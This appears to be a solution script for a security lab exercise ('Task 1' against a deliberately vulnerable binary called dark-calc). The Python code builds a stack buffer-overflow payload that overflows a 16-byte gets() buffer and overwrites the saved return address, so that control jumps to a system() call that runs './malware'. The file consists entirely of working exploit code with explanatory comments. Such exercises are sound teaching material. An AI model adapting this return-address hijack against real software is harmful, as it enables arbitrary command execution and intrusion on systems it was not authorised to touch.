#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Hijack input()'s saved return address so that the function returns into
eval() at the instruction that calls system(command_buf), skipping the
"echo $((" / "))" wrapping and executing our raw input as a shell command.

input()'s frame (dark-calc is non-PIE, and init_fixed_stack() pins the
stack at 0x7210_800000 on purpose, so these addresses are stable):

    [rbp-0x10, rbp)   expression[16]   <- gets() writes here
    [rbp]             saved rbp
    [rbp+8]           return address   <- we overwrite this
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

ADDR_RET   = 0x401A6B   # 0x401a6b: mov edi,0x6030d0 ; 0x401a70: call system
OFF_TO_RET = 0x18       # 16 bytes buffer + 8 bytes saved rbp

payload  = b"./malware\x00"                 # strcpy() puts this into command_buf
payload += b"A" * (OFF_TO_RET - len(payload))
payload += p64(ADDR_RET)
payload += b"\n"                            # gets() stops at the newline

sys.stdout.buffer.write(payload)